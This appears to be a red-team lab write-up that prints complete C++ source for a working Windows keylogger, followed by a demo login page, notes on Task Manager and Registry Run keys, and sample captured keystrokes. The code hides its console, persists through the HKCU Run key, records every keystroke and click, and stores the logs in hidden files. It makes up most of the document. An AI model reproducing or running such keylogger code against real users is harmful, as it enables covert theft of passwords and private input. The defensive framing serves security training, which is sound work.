# Red Teaming: Write A Standalone Keylogger

---

## Objectives
- Understand the basic concepts of keylogging.
- Analyze Windows process execution using Task Manager.
- Understand Windows startup mechanisms and Registry Run keys.
- Examine the relationship between keyboard input and recorded events.
- Identify security risks associated with hidden logging files.
- Understand the importance of endpoint monitoring and persistence detection.

---

## Tools & Technologies
- Windows 10 Virtual Machine
- Dev-C++ IDE
- C++ Programming Language
- Windows Task Manager
- Windows Registry
- HTML
- Web Browser
- PowerShell

---

## Lab Steps
### Step 1 – C++ Source Code Preparation

- Reviewed the supplied C++ source code.
- Identified Windows API functions used by the program.
- Examined the code structure and its logging-related functionality.

```cpp
 #include <iostream>
 #include <windows.h>
 #include <ctime>      // For timestamp
 #include <sstream>    // For constructing filename
 #include <fstream>    // For file operations
 #include <string>     // For string manipulation
 
 using namespace std;
 
 void AddToStartup() {
     // Get the current executable path using the wide-character version of GetModuleFileName
     wchar_t filePath[MAX_PATH];
     GetModuleFileNameW(NULL, filePath, MAX_PATH);  // Get the path of the current executable
 
     HKEY hKey;
     // Create or open the registry key for startup (HKEY_CURRENT_USER means it will only affect the current user)
     LONG createStatus = RegCreateKeyW(HKEY_CURRENT_USER, L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", &hKey);
 
     if (createStatus == ERROR_SUCCESS) {
         // Set the registry value to add the executable to the startup list
         LONG status = RegSetValueExW(hKey, L"MyKeylogger", 0, REG_SZ, (BYTE*)filePath, (wcslen(filePath) + 1) * sizeof(wchar_t));
         
         if (status == ERROR_SUCCESS) {
             cout << "Keylogger successfully added to startup!" << endl;
         } else {
             cerr << "Error setting registry value!" << endl;
         }
 
         // Close the registry key handle
         RegCloseKey(hKey);
     } else {
         cerr << "Error creating/opening registry key!" << endl;
     }
 }
 
 string CreateDynamicLogFile() {
     // Generate a dynamic file name based on timestamp
     time_t now = time(NULL);
     struct tm* localTime = localtime(&now);
 
     stringstream filename;
     filename << "log_"
              << localTime->tm_year + 1900 << "_"
              << (localTime->tm_mon + 1) << "_"
              << localTime->tm_mday << "_"
              << localTime->tm_hour << "_"
              << localTime->tm_min << "_"
              << localTime->tm_sec << ".txt"; // Second
 
     return filename.str();
 }
 
 void HideLogFile(const string& filename) {
     DWORD attributes = GetFileAttributes(filename.c_str());
     if (attributes == INVALID_FILE_ATTRIBUTES) {
         cerr << "Error getting file attributes for " << filename << endl;
         return;
     }
 
     // Set file attributes to hidden
     if (SetFileAttributes(filename.c_str(), attributes | FILE_ATTRIBUTE_HIDDEN)) {
         cout << "Successfully set file to hidden: " << filename << endl;
     } else {
         cerr << "Failed to set file to hidden: " << filename << endl;
     }
 }
 
 int Save(int _key, const char* file) {
     ofstream OUTPUT_FILE(file, ios::app);
     if (!OUTPUT_FILE.is_open()) {
         cerr << "Error opening file!" << endl;
         return -1;
     }
 
     // Save key inputs to file
     switch (_key) {
         case VK_SHIFT: OUTPUT_FILE << "[SHIFT]"; break;
         case VK_BACK: OUTPUT_FILE << "[BACKSPACE]"; break;
         case VK_LBUTTON: OUTPUT_FILE << "[L_CLICK]"; break;
         case VK_RBUTTON: OUTPUT_FILE << "[R_CLICK]"; break;
         case VK_RETURN: OUTPUT_FILE << "[ENTER]"; break;
         case VK_TAB: OUTPUT_FILE << "[TAB]"; break;
         case VK_ESCAPE: OUTPUT_FILE << "[ESCAPE]"; break;
         case VK_CONTROL: OUTPUT_FILE << "[CTRL]"; break;
         case VK_MENU: OUTPUT_FILE << "[ALT]"; break;
         case VK_CAPITAL: OUTPUT_FILE << "[CAPS LOCK]"; break;
         case VK_SPACE: OUTPUT_FILE << "[SPACE]"; break;
         default: OUTPUT_FILE << (char)_key;
     }
 
     OUTPUT_FILE.close();
     HideLogFile(file);
 
     return 0;
 }
 
 int main() {
     // Hide the console window
     FreeConsole();
 
     // Copy the executable to the Startup folder (ensures persistence)
     AddToStartup(); // Using the updated AddToStartup function
 
     // Create and hide the log file
     string logFilename = CreateDynamicLogFile();
     cout << "Log file created: " << logFilename << endl;
 
     ofstream logFile(logFilename.c_str());
     if (logFile.is_open()) {
         logFile.close();
     } else {
         cerr << "Error creating log file!" << endl;
         return -1;
     }
 
     HideLogFile(logFilename);
 
     char i;
     while (true) {
         Sleep(10); // Reduce CPU usage
         for (i = 8; i <= 255; i++) {
             if (GetAsyncKeyState(i) == -32767) {
                 Save(i, logFilename.c_str()); // Save key presses to the log file
             }
         }
     }
 
     return 0;
 }
```

### Step 2 – HTML Login Page Preparation

- Created a file named `login.html`.
- Designed a fictional login form.
- Included username and password input fields.
- Prepared fictional credentials for controlled testing.

```html
 <!DOCTYPE html>
 <html lang="en">
 <head>
     <meta charset="UTF-8">
     <meta name="viewport" content="width=device-width, initial-scale=1.0">
     <title>Demo Login Page</title>
 </head>
 <body>
     <h1>Login</h1>
     <form>
         <label for="username">Username:</label><br>
         <input type="text" id="username" name="username"><br><br>
         <label for="password">Password:</label><br>
         <input type="password" id="password" name="password"><br><br>
         <button type="submit">Login</button>
     </form>
 </body>
 </html>
```

### Step 3 – Process Monitoring

- Examined Windows process execution using Task Manager.
- Opened the Details tab.
- Reviewed process information, including process identifiers (PID), image names, and resource usage.

### Step 4 – Windows Startup Mechanism Analysis

- Studied the Windows Registry Run locations.
- Identified the difference between:
  - HKEY_CURRENT_USER
  - HKEY_LOCAL_MACHINE
- Reviewed how Windows startup mechanisms can automatically launch applications.
- Examined the security implications of unauthorized startup entries.

### Step 5 – Input Monitoring Behavior Analysis

- Opened the fictional `login.html` page in a web browser.
- Used fictional test credentials.
- Examined the resulting test log.
- Identified recorded text and mouse-event markers.
- Analyzed the privacy and security implications of keyboard monitoring.

### step 6 - Observed Results

The lab demonstrated the following observations:

- Windows process information can be inspected through Task Manager.
- Windows Registry Run keys are associated with automatic application startup.
- Keyboard monitoring can expose sensitive user input.
- Mouse events can also appear in recorded event logs.
- Hidden logging files create additional security and privacy risks.

Example observed log output:

```text
[L_CLICK][R_CLICK][L_CLICK]
USER1
[L_CLICK]
0000
[L_CLICK][L_CLICK]
```

The credentials shown above are fictional test values.

---

## My Solution:

[View My Solution:](https://youtu.be/XPxkSYCna-E)

---
